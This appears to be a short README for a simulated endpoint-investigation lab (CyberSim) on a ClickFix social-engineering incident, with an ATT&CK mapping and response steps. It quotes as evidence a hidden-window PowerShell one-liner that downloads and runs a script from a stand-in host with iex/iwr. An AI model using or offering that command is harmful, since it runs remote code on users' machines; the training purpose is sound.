# PowerShell ClickFix Investigation

## 1. Case Overview

**Platform:** CyberSim
**Category:** Endpoint Investigation
**Case:** PowerShell reached out, a minute after a news site
**Difficulty:** Intermediate

## 2. Initial Access

The user reported visiting a news website and encountering
a fake human verification prompt.

The prompt instructed the user to press Windows+R,
paste a command using Ctrl+V, and press Enter.

This behaviour is consistent with a ClickFix social
engineering technique.

## 3. Endpoint Investigation

### PowerShell Activity

PowerShell activity was detected by endpoint protection.

**Command line:** ```powershell -w h -nop -c "iex (iwr https://edge-static-cdn.example/v.txt -UseBasicParsing)"```

**Parent process:** explorer.exe

**Timestamp:** 2026-12-27 09:08:32 UTC

### 4. Security Detection

The user reported that a Defender popup indicated
something had been blocked.

An analyst also reported an antivirus detection
on the PowerShell command line.

## 5. MITRE ATT&CK Mapping

| Technique | Description |
|---|---|
| T1204.004 | Malicious Copy and Paste |
| T1059.001 | PowerShell |

## 6. Scope

The affected endpoint and user activity should be
documented using the available evidence.

The user's cloud account was not established
as compromised.

## 7. Incident Response

- Block the malicious domain through proxy/DNS.
- Notify the client through an incident report.

## 8. Tools and Techniques

- CyberSim
- Endpoint detection analysis
- PowerShell investigation
- MITRE ATT&CK mapping

## Report

[View Full Investigation Report](./REPORT.md)
